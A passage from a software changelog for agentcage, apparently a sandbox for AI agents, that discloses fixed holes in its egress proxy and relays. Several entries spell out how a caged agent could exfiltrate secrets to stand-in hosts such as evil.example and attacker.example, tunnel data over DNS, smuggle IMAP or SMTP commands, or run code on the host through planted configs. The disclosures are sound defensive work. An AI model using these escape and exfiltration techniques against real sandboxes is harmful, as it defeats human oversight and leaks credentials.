# Changelog

All notable changes to this project will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

## [0.55.1] - 2026-12-27

### Security

- **wasmtime 52.0.1** ([RUSTSEC-2026-0633](https://rustsec.org/advisories/RUSTSEC-2026-0633) to [-0643](https://rustsec.org/advisories/RUSTSEC-2026-0643), [-0646](https://rustsec.org/advisories/RUSTSEC-2026-0646) to [-0648](https://rustsec.org/advisories/RUSTSEC-2026-0648) and [-0691](https://rustsec.org/advisories/RUSTSEC-2026-0691) to [-0693](https://rustsec.org/advisories/RUSTSEC-2026-0693)). The egress runs custom inspectors on wasmtime, and 49.0.6 has seventeen advisories against it with no fixed 49.x release. Some concern features the egress does not build (async, GC, Winch). Among those that concern what it does use are a guest that does far more work than its fuel allowance pays for (RUSTSEC-2026-0638) and missing Spectre guards on bulk memory operations when bounds are checked explicitly (RUSTSEC-2026-0639). Only cages with custom inspectors run guest code. Rebuild cages with `agentcage cage update <name>` to get the new egress.

### Changed

- **Rust dependencies updated**, among them rustls 0.23.49, h2 0.4.21, tokio 1.55 and ureq 3.6. rustls now prefers P-384 to X25519 for key exchange with the clients in a cage, which costs a new connection one more round trip on the host. Towards upstream servers the egress still offers X25519 first. TLS still uses the ring provider: ureq's `rustls` feature brings in aws-lc-rs since 3.6, so the egress names ring itself.

- **Templates are rendered with minijinja 3.** The files agentcage generates are unchanged, byte for byte, but a scaffold of your own can render differently where minijinja 3 follows Jinja2 more closely: a list or map printed as is (`{{ items }}`) quotes strings like Python, `round` rounds half to even, and a division by zero is an error. The `indent` and `default` filters now bind keyword arguments by name: `first=false` used to indent the first line, and a misspelled keyword or a surplus argument was accepted; now both are errors.

### Fixed

- **`cage backup --include-secrets` and vm cages could not read secrets stored with `systemd-creds`.** The host decrypted a cage's `.cred` files without the key scope and the credential name they were encrypted with. For a non-root user, whose secrets are encrypted with the per-user key by default, `systemd-creds` then asked for the system key and failed with `InteractiveAuthenticationRequired`; in system scope it refused the credential because the name did not match. A backup with `--include-secrets` stopped with `could not decrypt secret`, and a vm cage deployed with a `failed to bridge encrypted secret` warning and without the secret. Both now use the cage's `secrets.scope` and the secret's name, as `secret set` and the egress already do. Container cages were not affected at run time, and no stored secret has to be set again; run `agentcage cage update <name>` on a vm cage that showed the warning.

- **`secret set` on a running vm cage deleted the VM's copy of an encrypted secret.** The VM cannot decrypt the host's `systemd-creds` files, so its egress takes each secret from the VM's podman store. `secret set` removed that copy and did not write a new one. The running egress got the new value, but one that systemd restarted inside the VM, after a crash for example, did not start until the next `cage restart` or `cage update`. Also, a copy of the secret in the host's podman store, which `cage restore` creates, was kept, and the next deploy copied that old value over the new one. `secret set` now writes the new value to the VM's store and removes the host's copy. On a Mac, where the value is kept in the keychain, the VM's copy is now updated too; it used to keep the old value until the next deploy. Run `agentcage cage restart <name>` on a running vm cage whose secrets were changed with an earlier release. If that cage was created by `cage restore`, set those secrets again instead.

- **A secret removed with `secret rm` could come back on a vm cage.** `cage restore` leaves a vm cage's secrets in the host's podman store, and each deploy copies them into the VM. `secret rm` on a running cage removed the VM's copy but not the host's, so the next `cage restart` or `cage update` brought the secret back. It now removes both. While the VM is stopped its own copy cannot be removed, and `secret rm` reported success although the cage would use the secret again at the next start; it now warns and says to start the cage and run the command again. If you removed a secret from a restored or stopped vm cage, start the cage, check `agentcage secret list <name>`, and remove the secret again if its status is still `ok`.

## [0.55.0] - 2026-11-28

### Security

- **wasmtime 49.0.6 and rustix 1.1.6** ([RUSTSEC-2026-0566](https://rustsec.org/advisories/RUSTSEC-2026-0566) to [RUSTSEC-2026-0573](https://rustsec.org/advisories/RUSTSEC-2026-0573), [RUSTSEC-2026-0486](https://rustsec.org/advisories/RUSTSEC-2026-0486)). The egress runs custom inspectors on wasmtime, and 49.0.5 had eight advisories against it, each a guest-triggered abort, panic or unbounded allocation; rustix 1.1.5 had one soundness advisory in its xattr functions, which agentcage does not call. Rebuild cages with `agentcage cage update <name>` to get the new egress.

- **A caged agent could crash its egress with one small Policy API request.** agentcage's own JSON parser recursed once per nested array or object with no limit, and the Policy API reads the cage's request body with it on a worker thread with a 2 MiB stack. A `POST https://agentcage.local/v1/allowlist/requests` (or `/removals`) whose body was about 7000 `[` characters, which is under the 8 KiB body cap and needs no credentials, overflowed that stack, and a stack overflow aborts the process rather than failing the request. Each crash emptied the watcher's recent-traffic ring, the decider's rate-limit buckets and the set of hosts marked as poisoned, and restarted the watcher's scan timer, and the cage could repeat it at will. The same parser reads capture and audit lines, backup manifests, state files and LLM provider replies, on the host as well as in the egress. The parser now refuses a document that nests arrays and objects more than 128 deep with an ordinary parse error, so every caller treats it like any other malformed JSON: the Policy API answers `400 {"error": "invalid JSON body"}`. No legitimate document comes near the limit (the deepest that agentcage reads or writes nests about a dozen levels). Run `agentcage cage update <name>` to rebuild existing cages with the new egress.

- **A cage could send a secret to any host and port when its rule had `inject_body: true`.** The egress took an HTTP/1 request target as the path without checking that it starts with `/`, and `inject_body` replaced the placeholder in the whole URL and then re-read scheme, host and port from the result. So `GET @evil.example/collect?x=<placeholder>` with `Host: api.target.com` was judged by the allowlist, `inject_to` and every inspector as a request to `api.target.com`, became `https://api.target.com@evil.example/collect?x=<secret>` at injection, and went to `evil.example` with the real value in the URL, headers and body, on any port, past the forward proxy's port restriction. A placeholder in the host name re-targeted the request the same way, to the host the value spelled. Now a request target that is not origin-form (`/path`), or `*` on `OPTIONS`, is answered `400` and the connection closed (HTTP/2 `:path` follows the same rule), and URL injection replaces the placeholder in the path and query only: a request whose injection would change its scheme, host or port, or that has a placeholder in its host name, is not sent and gets a `502` with an `internal_error` audit line. A config that relied on a placeholder in the host name (`https://<placeholder>.example.com/`) stops working; put the real host name in the cage instead. Rebuild cages with `agentcage cage update <name>` to get the new egress.

- **A compressed request body could carry data past every inspector.** The egress inspects a decoded copy of a request body and forwards the body as the cage sent it, and the decoder read less than a server does: only the first member of a `gzip` body, nothing after the end of a `gzip` or `deflate` stream, and a `gzip` or `zstd` stream that was cut short as far as it went. A cage could send `Content-Encoding: gzip` with a harmless first member followed by a second one holding secrets or bulk data: the secrets, entropy, content-type and body-size inspectors, custom inspectors and the literal-secret check of `secret_injection` saw only the first, while the upstream decoded both. Request bodies are now decoded strictly: every `gzip` member and every `zstd` frame is read, and a body with bytes after the end of its stream, a stream that is cut short, or a `zstd` skippable frame is refused with a `502` and an `internal_error` audit record, like any other body that cannot be decoded. A placeholder in a later `gzip` member is now injected too. Response bodies are decoded as before. Rebuild cages with `agentcage cage update <name>` to get the new egress; a client that sends such a malformed compressed request, which no standard encoder produces, now gets the `502`.
- **`cage backup` archives and `cage har -o` exports were world-readable.** Both were created with the process umask, so under the usual `022` the file was `0644`, and `cage backup` writes to the current directory by default. A backup holds `cage.yaml`, the capture log (full request and response bodies, cookies), the contents of the cage's named volumes and, with `--include-secrets`, every secret in plaintext; a HAR export is the capture log. Taken in `/tmp`, a shared project directory or a `0755` home, either could be read by any other local user. Both also followed a symbolic link at the output path, so a link planted in a shared directory under the name a backup was about to use sent the archive wherever it pointed. Now both files are created `0600` whatever the umask, written under a temporary name in the same directory and renamed into place, so an existing file at the output path is replaced by a `0600` one and a failed write no longer leaves a truncated archive. A symbolic link at the output path is refused with an error. An existing FIFO or device (`-o /dev/null`, a pipe into an encryption tool) is still written in place. Archives and exports made by earlier releases keep the mode they were written with: run `chmod 600` on the ones you have kept, and treat any that sat in a directory other users could read as disclosed.

- **`cage restore` could be made to write files outside its staging directory, and to read host files into a cage's secrets.** Extraction judged each symbolic link in an archive by the text of its target, then wrote later members through the links it had created. Links that each stayed inside the archive could be chained (`x -> .`, then `x/y -> ..`, which lands one directory higher than it was judged at) until a regular member was written anywhere the operator could write, with its parent directories set to mode 0700. This happened before the archived config was validated, and with `--no-start`. In the other direction, a `secrets/KEY` that was a link was read through and stored as the cage's secret. Now extraction refuses any member whose path passes through, or lands on, a symbolic link, never replaces a directory with a file or a link, and refuses a link whose target has `..` after a directory name (`a/../b`). `cage restore` refuses an archive with a link anywhere but under `config/`, or with one there that points out of `config/`, and reads `cage.yaml`, `metadata.json`, secrets, volume tars and the capture and audit logs only when they are regular files. `cage backup` skips a link whose target has `..` after a directory name, with a warning, as it already did for a link out of the config dir. Backups made by `cage backup` restore as before; only restore archives you trust.

- **A caged agent could plant a scaffold that the operator's next `agentcage run` rendered on the host.** Scaffolds in `<git-root>/.agentcage/scaffolds/` took precedence over user and built-in ones, an `aliases:` entry let a project scaffold of any name answer `claude-code`, and the shipped scaffolds mount the project read-write without masking `.agentcage/`. An agent could therefore write `/workspace/.agentcage/scaffolds/zz/` with `aliases: [claude-code, claude]`, and the next `agentcage run claude-code` used its `cage.yaml.j2` with no notice. That config is trusted on the host: it can run a host command through `secret_injection[].source: "cmd:..."` and mount host paths. Now a project scaffold never answers a name or alias that a user or built-in scaffold already has, unless the command is given the new `--project-scaffold` flag (`run`, `init`, and `scaffold create`, `show`, `edit` and `export`); without the flag a `note:` on stderr names the project scaffold that was ignored. A project scaffold with a name nothing else uses still works, and a `note:` names its directory every time it is used. `scaffold list` and `init --list-scaffolds` still show project scaffolds and where they come from. Every shipped scaffold that mounts the project also masks `/workspace/.agentcage/` with a tmpfs copy, so the cage can read the directory but its writes never reach the host. If you rely on a project scaffold that shadows a built-in or user scaffold, pass `--project-scaffold` or rename it. New `agentcage run` sessions and newly rendered configs get the mask. A cage that already exists keeps the config it was created with, so add the `/workspace/.agentcage/` tmpfs entry to its `cage.yaml`, and to your own scaffolds and configs that mount a project read-write.

- **A caged agent could make git on the host run its code by editing `.git/config`, which the `.git/hooks` mask did not cover.** The scaffolds mask `/workspace/.git/hooks/` so an agent cannot plant a hook, but `/workspace/.git/config` one directory up stayed writable, and `core.fsmonitor`, `core.hooksPath`, `core.sshCommand`, `core.pager`, a `filter.*` driver, an alias or `include.path` set there made the operator's next `git status` or `git commit` in the project run a program the agent chose. Now, wherever a cage masks `<dir>/.git/hooks` inside a host bind, agentcage also binds `<dir>/.git/config` read-only over itself when the file exists; a config that is a symlink is not bound and a warning says so. On apple-container, a project whose `.git` is a file used to start with the hooks mask skipped and a warning that the hooks were "not reachable through this bind"; that was only true for a real worktree or submodule, so a start is now refused when the `gitdir:` pointer resolves inside the bind or cannot be resolved, which are layouts an agent can create itself. Inside the cage, git can no longer change the repository's config: `git config --local`, `git remote add`, `git push -u` and creating a branch that tracks a remote branch fail to write `.git/config`; use `git -c`, `GIT_CONFIG_*` or `git config --global` (for example `git config --global branch.autoSetupMerge false`). This does not make a read-write project bind safe to use on the host: the agent can still replace `.git` as a whole, add a `.git/commondir` file, change a submodule's config or write `.envrc`, `.vscode/tasks.json`, a `Makefile` and other files that host tools execute. The security model now lists these as a residual risk, and no longer says the masks are applied to every `/workspace` bind: they are entries in the scaffolds' `container.tmpfs`. Run `agentcage cage update <name>` on container and vm cages to regenerate their units with the new bind (apple-container cages get it on their next start), and inspect `.git/config` in projects that earlier cages could write to.

- **A domain granted by the Policy API decider is no longer copied into `cage.yaml` on its own.** `agentcage domain list` and `agentcage cage grants <name> sync` ran a reconcile that appended every runtime grant to `domains.allow` and removed it from the grants overlay, so a decision of the in-egress LLM decider became the operator's baseline the next time anyone listed the cage's domains. A baseline entry is treated as vetted by the operator: the private-address (DNS rebinding) guard stops applying, so whoever controls the granted name's DNS could repoint it at `169.254.169.254` or an RFC 1918 address afterwards; the traffic watcher can no longer revoke it and `POST /v1/allowlist/removals` answers `403`; it no longer counts against the limit of 32 runtime grants, which therefore reset each time the overlay was emptied; and it stays in `cage.yaml` for good, across a destroy and recreate. The copy dated from when the host had to write the allowlist for a granted name to resolve, which the egress has done itself since the grants watcher was removed. The reconcile now only prunes: it removes `domains.allow` entries whose `domains.expires` time has passed, including TTL'd grants an older release promoted, and drops expired grants from the overlay. A runtime grant stays in the overlay, where the egress reloads it at start-up, so it keeps working across egress restarts and `agentcage cage update`; it is gone when the cage is destroyed and created again. The only way into the baseline is `agentcage cage grants <name> promote <domain>`. `agentcage domain list` now shows runtime grants after the baseline, marked `[runtime grant]`, and `--json` has them in a new `runtime_grants` list. Three things to do after upgrading. Promote the grants you want to keep, since nothing does it for you any more and a cage that reaches 32 live grants gets `409` on further requests until some are promoted, revoked or expired. Review what earlier releases already promoted: those entries are still in `domains.allow`, each has a `policy_grant_applied` record in `~/.local/share/agentcage/<name>/policy-audit.jsonl`, and `agentcage domain rm <name> <domain>` removes one. And update anything that reads `cage.yaml` or `domain list` expecting to find granted domains among the allowlist entries. The host CLI is the only part that changes; cages do not need rebuilding.

- **apple-container: nothing in the cage contained IPv6, and its IPv4 lockdown was best-effort.** `cage-init.sh` removed only the IPv4 default route, and its host-gateway drops and its UDP port 53 owner rule were `iptables` rules; the one IPv6 rule dropped ICMPv6 redirects. If the vmnet network gave the cage microVM an IPv6 address (Apple's `container` networks can carry an IPv6 prefix, and a link-local address needs none), a workload could reach the internet and the macOS host over IPv6 without passing the egress: no allowlist, no secret injection, no audit. This was found by reading the code and was not reproduced in a running cage. Separately, every rule of the lockdown only logged a warning when it failed, and a missing `iptables` skipped all of it, so a kernel without the `owner` match left direct DNS to any resolver and the host's services reachable behind a log line; the egress's `ip6tables -P FORWARD DROP` was a warning as well. Now `cage-init.sh` first sets `ip6tables` policy `DROP` on `INPUT`, `OUTPUT` and `FORWARD` with only loopback accepted and removes IPv6 default routes, and every rule in its stages 0 and 0' is fatal: the cage exits with status 5 (IPv6) or 6 (IPv4) and `cage start` fails instead of starting an open cage. The egress exits with status 18 if it cannot drop IPv6 forwarding. Both skip the IPv6 rules only on a kernel with no IPv6 stack. Workloads lose any IPv6 connectivity they had on `apple-container`; IPv6 loopback still works. Run `agentcage cage update <name>` to rebuild existing cages. A cage image without `iptables` and `ip6tables` (agentcage installs both on Debian, Ubuntu and Alpine bases) no longer starts on `apple-container`; `container logs <name>` names the rule that failed.

- **container/vm: the cage network no longer runs Podman's own DNS server, which on older hosts resolves any name for the workload.** The per-cage network was created `Internal=true` with Podman's DNS left on, so Podman ran aardvark-dns on the bridge gateway (`10.89.X.1:53`), an address the workload reaches directly without going through the egress. aardvark-dns before 1.11.0 forwards external names from an internal network to the host's resolvers, so on a host that ships one (1.4.x is still common) a workload could run `dig @10.89.X.1 <data>.attacker.example TXT` and move data in and out over DNS, past the cage's dnsmasq allowlist, the proxy and the audit log. This is read from the aardvark-dns 1.11.0 release notes ("Do not allow 'internal' networks to access DNS") and has not been reproduced against a running cage. The network unit now sets `DisableDNS=true`, so no aardvark-dns serves that bridge on any version. Nothing used it: the cage and the egress have fixed addresses and never look each other up by name, the cage's `/etc/resolv.conf` names the egress, and the egress resolves through its own dnsmasq. Podman does not change an existing network, so run `agentcage cage update <name>` for every cage on the `container` and `vm` backends: the update stops the cage, removes its network when Podman reports DNS enabled on it, and recreates it on the same subnet (it prints `Recreating network <name>-net without Podman DNS`). If the network cannot be removed because another container is attached to it, the update warns and leaves it as it was. To check, `podman network inspect <name>-net` shows `"dns_enabled": false` (inside the Lima guest on the `vm` backend). On Linux, `agentcage doctor` now warns when the host's aardvark-dns is older than 1.11.0; it cannot see the one inside a Lima guest. `apple-container` cages have no Podman network and are unaffected.

- **Linux: secrets that were meant to be encrypted at rest were also kept in cleartext in the Podman secret store.** On the container backend the egress unit decrypted every `systemd-creds` secret into `podman secret create` at each start and never removed it, and Podman's default `file` driver stores values unencrypted (base64 in a `0600` `secretsdata.json` under the user's container storage), so each value stayed readable on disk for as long as the cage existed, running or stopped. `agentcage run -s KEY=VALUE`, a rule's `source: env:` / `source: cmd:` value and the secrets in a `cage restore` went straight to the same store without consulting `secrets.allow_plaintext`. Now the egress unit decrypts each `.cred` file into its tmpfs staging directory (`$XDG_RUNTIME_DIR/agentcage/<name>/secrets/`), which it already read first, and removes that directory when it stops; a `systemd-creds` secret no longer has a `Secret=` line or a Podman store entry. `run -s`, `env:` / `cmd:` sources and `cage restore` store through the cage's configured backend like `agentcage secret set`: encrypted with `systemd-creds`, in the Podman store only with `secrets.allow_plaintext: true` (or `backend: plaintext`), and refused otherwise, so on a host that cannot encrypt they now fail with `no encrypting secret backend is available and secrets.allow_plaintext is not set` where they used to succeed. `secret list`, `cage show` and `cage backup --include-secrets` read `.cred` files as well as the Podman store. Run `agentcage cage update <name>` on each existing container cage: the new unit removes the leftover Podman copies at its next start, and `cage destroy` removes them too, also with `--keep-secrets` (the `.cred` file is what is kept). The values were on disk in cleartext until then, so rotate any credential whose host disk or backups may have been read. The vm backend still copies values into the Podman store inside its Lima guest; `docs/reference/secrets.md` now says where each backend holds cleartext.
- **IMAP relay: a cage could run any IMAP command on the mailbox, past `write_mode` and the folder lists, and unaudited.** The relay forwards a literal's bytes unchecked once the upstream has answered `+`, and it knew that `+` belonged to the literal only by counting the commands still unanswered. That count could be driven wrong. A line that is only a tag (`a`) was forwarded but not counted, so the upstream's `a BAD` for it was credited to another command with the same tag, such as an `a IDLE` sent right after. With the count back at zero the relay forwarded a `SEARCH … {n+}`, took the IDLE's `+ idling` for the literal's go-ahead and streamed the n bytes through; the upstream, still in IDLE, read them as commands (`SELECT` of a denied folder, `STORE … \Deleted`, `EXPUNGE`), and no audit record was written. A variant needed no IDLE, only two commands sharing a tag. Now every line the relay forwards as a command is counted: a line with no command, an empty line, a command reusing the tag of one still unanswered, a command tagged `DONE` and an `IDLE` with arguments are answered `BAD` and not forwarded, and while an `IDLE` is in progress everything but `DONE` is refused the same way. Each refusal writes a `blocked` `imap_command` record, and a tagged response for a tag nothing unanswered carries no longer ends a command or a literal's wait. Clients that follow RFC 3501 and RFC 2177 see no difference; one that pipelines a command behind `IDLE` without `DONE`, or reuses a tag before its response, now gets `BAD`. See [Command sequence](docs/reference/protocol-relays.md#command-sequence). Rebuild cages with `agentcage cage update <name>` to get the new egress.

- **IMAP relay: `folder_allowlist` and `folder_denylist` could be bypassed by commands that reach a mailbox without naming it where the lists looked.** Three ways in, all confirmed against the relay. With `folder_denylist: [Work/Secret]` and the default `write_mode: full`, `RENAME Work W2` followed by `SELECT W2/Secret` opened the denied folder, because only the old name of a `RENAME` was judged and only by exact match. `APPEND INBOX CATENATE (URL "/Secret/;UID=1")` (RFC 4469) made the server copy a message out of a denied or non-allowlisted folder into an allowed one. `GENURLAUTH` followed by `URLFETCH` (RFC 4467) returned a message body from any folder, in every `write_mode`. Now, while either list is set: `RENAME` and `DELETE` of a parent of a denied folder are refused, and the new name of a `RENAME` must pass both lists and may not sit over or under a denied folder or over an allowlisted one (`/` and `.` both count as the hierarchy delimiter, which can refuse a rename on a server that uses the other one); `GENURLAUTH`, `URLFETCH` and `RESETKEY` are refused; an `APPEND` or `REPLACE` with a `CATENATE` `URL` part is refused (`TEXT`-only lists pass), by closing the session when the part only appears after a literal; and `CATENATE`, `URLAUTH` and `URLAUTH=BINARY` are no longer advertised. Separately, in every configuration, a command line holding a control character (TAB included) or whose tag and command are not exactly one space apart is now refused with `BAD`: the relay split words at TAB, VT and FF, so `a1<TAB>X EXPUNGE` passed `write_mode: none` as the unknown command `X` while a server splitting only at spaces would run `EXPUNGE`. Operators relying on a denylist should note that a rename into a denied folder's tree (for example `RENAME Foo Trash/Foo` with `Trash` denied) is now refused, and that with an allowlist a folder can only be renamed to another allowlisted name. Rebuild cages with `agentcage cage update <name>` to get the new egress. See [Folder lists](docs/reference/protocol-relays.md#folder-lists).

- **SMTP relay: a cage could send mail to any address past a `recipient_allowlist.domains` list, and a misspelt allowlist key allowed every recipient.** The relay never checked the syntax of envelope addresses. It took whatever stood between `<` and `>`, read the text after the last `@` as the domain, and sent the cage's text upstream as it was. With `domains: [example.com]`, `RCPT TO:<evil@evil.test (.example.com>` passed the allowlist; a mail server that still accepts RFC 822 comments in envelope addresses (Postfix does unless `strict_rfc821_envelopes` is set) can deliver it to `evil@evil.test`. A tab in place of the comment worked too, and so did bare CRs, which also put extra commands on the upstream connection (`MAIL FROM` had the same hole when `sender_allowlist` was empty). Because the recipient counted as allowlisted, the `secrets`, `entropy` and `content-type` inspectors were skipped for that message by default. Exact-address lists were not affected. The relay now parses `MAIL FROM` and `RCPT TO` as exactly one RFC 5321 mailbox, answers `501` to anything else, matches domains label by label on the parsed domain (a `domains` entry no longer covers a local part with `%`, `!` or a quoted `@`, which some mail servers route on to another domain), and sends the upstream the parsed address rather than the cage's text; a command line with a bare CR, a bare LF or a NUL gets `500`. Separately, `cage create` and the egress accepted any key under a relay's `policy` and `recipient_allowlist`, so `recipient_allowlist: {domain: [example.com]}` or a misspelt `recipient_allowlist` loaded as an empty allowlist, which means "any recipient". Unknown keys there are now errors, the allowlists must be lists of strings, and every entry must be an address or a plain domain. Rebuild cages that use an SMTP relay with `agentcage cage update <name>` to get the new egress. A config with a stray `policy` key, or an allowlist entry that could never match (`*.example.com`, `.example.com`, `Name <user@example.com>`), is now refused with a message naming it: write `example.com`, which already covers its subdomains. Clients that sent addresses with a trailing dot, an unencoded internationalised domain or a source route now get `501`; see [Envelope addresses](docs/reference/protocol-relays.md#envelope-addresses).

- **A small compressed body could abort the whole egress.** To inspect and redact a body the egress removes its `Content-Encoding` into a copy, and the `gzip`, `deflate`, `br` and `zstd` decoders had no output limit: the copy was only checked against `egress.max_body_bytes` and reserved on the body budget after it had been decoded whole. About 300 KB of gzip decodes to 300 MB, and a few KB of zstd to gigabytes, so a cage process (with a request) or an upstream (with a buffered response; `zstd` is always buffered) could push the egress past its address-space limit, where the failed allocation aborts the process: every connection of the cage drops and the poisoned-host set, rate buckets and watcher history are lost. The Policy API decoded a control-host body the same way before its 8 KiB check. Now every decode stops as soon as its output would pass the per-body limit (8 KiB for the Policy API), grows its buffer fallibly, and reserves each growth on the body budget before allocating it, including the window a zstd frame declares; zstd is decoded in steps instead of a whole frame at once. A request that decodes past the limit gets a `413` with a `blocked` record, a buffered response the `502` of a response body over the limit with an `upstream_error` record, and either a `503` when the budget has no room for the copy (that was a `502` `internal_error`). Nothing to configure, unless a workload sends or receives compressed bodies that decode to more than 256 MiB: those now need `egress.max_body_bytes` raised (and `egress.body_budget_bytes` at least as large). Rebuild cages with `agentcage cage update <name>` to get the new egress.

- **egress: a blocklisted domain was reachable by adding a trailing dot to its name, and the per-host rate limit by changing its case.** The gates of the request pipeline each normalised the request host their own way. The SNI/Host check and the peer guard ignored case and a trailing dot, the domain inspector ignored case only, and the rate limit used the host exactly as sent. With `domains.block: [blocked.example]`, a request with `Host: blocked.example.` was allowed and forwarded to `blocked.example` (the same spelling in allowlist mode failed closed), a TLS request with SNI `blocked.example` and no `Host` header was judged by its destination address alone, and rotating `API.example.com`, `Api.example.com`, … gave each spelling a fresh rate-limit bucket. The inspector also lowercased with Unicode rules, so a `Host` with U+212A (the Kelvin sign) matched an entry spelled with an ASCII `k`. Now the egress puts the request host in one spelling (ASCII lowercase, trailing dots stripped) before any gate runs, and the rate limit, the allowlist or blocklist, the other inspectors, secret-injection matching, the upstream connection and the audit record all use it; a host that is neither an IP literal nor a DNS name of ASCII letters, digits, `-` and `_` is refused with a `400` and a `blocked` audit record; blocklist mode also checks the SNI of a request that names only an address; and `domains.allow` / `domains.block` entries have their trailing dots stripped too, so an entry written `example.com.` now matches (and its `expires` entry now applies). The `Host` header is still forwarded as the client sent it. Audit records now show hosts lowercased and without a trailing dot. Run `agentcage cage update <name>` to rebuild existing cages with the new egress; blocklist-mode cages were the ones exposed.

- **The egress proxy no longer lets a request with no `Host` header go upstream under the client's TLS SNI.** The SNI ↔ Host check only ran when a `Host` header was present, and for a request still aimed at its `CONNECT` target the upstream TLS handshake and certificate check used the client's SNI. A cage process could `CONNECT allowed.example:443`, send a `ClientHello` for `attacker.example` and then a request with no `Host` header (HTTP/1.0, or HTTP/2 without `:authority`): the allowlist, rate limit, secret injection and audit all saw `allowed.example`, while the egress connected to `allowed.example`'s address as `attacker.example` and sent no `Host`. On a CDN or front end shared by both names, which routes such a request by SNI, the request and its injected secret reached the attacker's tenant and the audit log named the allowed host. Now the SNI is compared with the host the request goes to (the `Host` name, or the `CONNECT` target or original destination when there is no `Host` header) and a difference is the usual `403` "SNI/Host header mismatch"; the upstream SNI and certificate name always come from that host; and a request forwarded without a `Host` header gets `Host: <host>[:port]` added. A `Host` whose port is not a number (`example.com:abc`) no longer passes the check either. A client that sends an SNI but no `Host` header through the transparent path is now refused, because its destination is an address; it must send a `Host` header. Rebuild cages with `agentcage cage update <name>` to get the new egress.

- **A request could switch off body inspection by what it said about its own body.** The `secrets` inspector skipped the body of any request declaring `image/*`, `audio/*`, `video/*`, `application/octet-stream` or `application/pdf`, so `Content-Type: image/png` on a plain-text body carried a credential past it; so did a mail through the SMTP relay with that header, where `secrets` blocks by default. Body text was also decoded with the request's own `charset=` parameter or byte-order mark, so an ASCII body sent as `application/json; charset=utf-16le` read as CJK characters that no pattern matches, while servers ignore the parameter and parse the bytes. The `content-type` inspector compared the raw header case-sensitively, so `Application/JSON`, or two `Content-Type` headers, skipped it. Now `secrets` scans every body whatever its type, in the declared charset and as plain UTF-8, and also scans the method and header names; `content-type` matches the media type case-insensitively, treats conflicting `Content-Type` values as text, and reads the body in both charsets for its base64 check. Nothing about what is forwarded changes. Expect new `secrets` flags (blocks on relays, or with `secrets.action: block`) for credential-shaped text inside uploads that were declared binary, and new `content-type` blocks for text bodies whose `Content-Type` was not lowercase; a host that legitimately sends those needs `secrets.allow_to_domains` or `content_type.host_exempt_content_types`. The opt-in `entropy` inspector still exempts bodies declared `image/*`, `application/gzip` or `application/zip`, because compressed data cannot be told from ciphertext by entropy. Rebuild cages with `agentcage cage update <name>` to get the new egress.

- **A cage could use the egress's block on leaked secrets to guess a short secret, quickly and without being noticed.** The egress blocks a request that carries a real secret value to a host outside that secret's `inject_to`. The `403` named the secret (`literal secret value NAME found …`), the check ran over the whole body before anything else, and nothing counted the blocks, so a compromised cage could post a body holding a million candidate values to any host name, learn from the `403` whether the secret was among them and which secret it was, and narrow it down in a few dozen requests; rotating host names avoided the per-host rate limit. A human password, a PIN or a short token was recoverable in seconds. Now the `403` reads `request blocked by egress policy; the reason is in the operator's audit log` and the secret's name stays in the audit record. The egress counts these blocks for as long as it runs, across all hosts and WebSocket messages: the third, and every one after it, writes a `secret_probe_suspected` audit record, which `agentcage cage audit` lists and the traffic watcher reports as a critical finding, and the egress then refuses every outbound request of the cage without reading it for 5 minutes, doubling with each further block up to 1 hour (the Policy API stays reachable; restarting the cage clears the count). `agentcage secret set`, `cage create -s` and the egress log warn when a secret value is shorter than 16 bytes. This makes guessing visible and slower but cannot prevent it: one blocked request can still single out one batch of candidates among thousands that passed, and a server that echoes its input answers the same question through response redaction, so a short secret remains guessable (see the Security Model, residual risk 6). Run `agentcage cage update <name>` to rebuild existing cages with the new egress, replace any secret shorter than 16 bytes with a long random credential where the service allows it, and treat a `secret_probe_suspected` record as a compromised cage. A cage that legitimately resends a real secret value (for example one it read from a mounted file) now loses all egress for the lockout instead of only the offending requests.

- **Response redaction missed four forms in which an honest upstream echoes a secret.** A secret shorter than 8 bytes echoed inside the base64 of the `Authorization: Basic` credential it was injected into (an httpbin-style `/headers` body, a debug or error page) came back intact, because base64 forms are only matched for values of 8 bytes or more and the Basic-aware redaction covered headers only. Base64 wrapped over lines (60 or 76 columns, as in the GitHub contents API and MIME, with LF, CRLF or JSON-escaped `\n`) was not matched when the secret straddled a line break. The HTTP/1 reason phrase (`HTTP/1.1 401 Invalid token <secret>`) was forwarded and captured as `statusText` unredacted. HTML character references (`&amp;`, `&#43;`, `&#x2F;`) were not matched, which mattered for secrets containing such characters. Now the egress remembers, per rule, the last 32 Basic credentials it sent with a short value and redacts their base64 in bodies, headers, WebSocket messages, the capture file and audit records; wrapped base64 is matched in buffered and streamed bodies and written back on one line with the placeholder; the reason phrase is redacted like a header value; and HTML references are matched. A streamed response now holds a newline back while the stream looks like wrapped base64 (16 or more base64 characters before it and one after), up to 8 MiB at a time, so a line of text ending in a long token is released when the next line starts. A secret too long for its encoded forms to be matched (tens of kilobytes) now skips its rule with a log line instead of crashing the egress. Double encodings, JavaScript `\xXX` escapes and short secrets in other base64 remain unmatched and are listed in the security model. Run `agentcage cage update <name>` to rebuild existing cages with the new egress.

- **Secret injection could be steered into places where the real credential left the trust boundary: headers a server stores or hashes, and plain-http requests.** The cage chooses the header its placeholder sits in and the URL scheme. Under the strict default a header was credential-bearing if its name merely contained `auth`, `key` or `token`, so `x-goog-meta-token: <placeholder>` on an upload to a world-readable bucket on an `inject_to` host stored the live token as object metadata readable from outside (likewise `x-amz-meta-*key*`, `x-ms-meta-*token*`), and `Sec-WebSocket-Key: <placeholder>` made the server answer with a SHA-1 of the secret; `inject_body: true` wrote into every header. Injection also ignored the scheme, so `curl http://api.example.com/ -H "Authorization: Bearer $PLACEHOLDER"` sent the real value unencrypted (port 80 is in the default `ports.tcp.allow`). Now content headers are never injected into, in either mode: any name with a `meta` or `idempotency` word, `Sec-WebSocket-*`, `x-goog-custom-audit-*` and `x-bz-info-*`. The strict match is by word instead of substring: the name, split on `-` and `_`, needs a word that is `authorization`/`authentication` or ends in `auth`, `key` or `token`, so `Authorization`, `x-api-key`, `apikey`, `x-auth-token`, `private-token`, `x-csrf-token` and the like still work while `x-keyboard-layout` no longer does. And nothing is injected into a request or WebSocket connection that leaves in cleartext: it is forwarded with the placeholder unreplaced and flagged in the audit log (`placeholder NAME not injected: request to HOST is not encrypted`). Operators: a rule that must inject into an excluded or keyword-less header lists it in `inject_headers` (an exact name there always wins); a rule for an upstream with no TLS endpoint sets the new `allow_plain_http: true` (`agentcage secret set --declare` writes it with the new `--allow-plain-http` flag). Run `agentcage cage update <name>` to rebuild existing cages 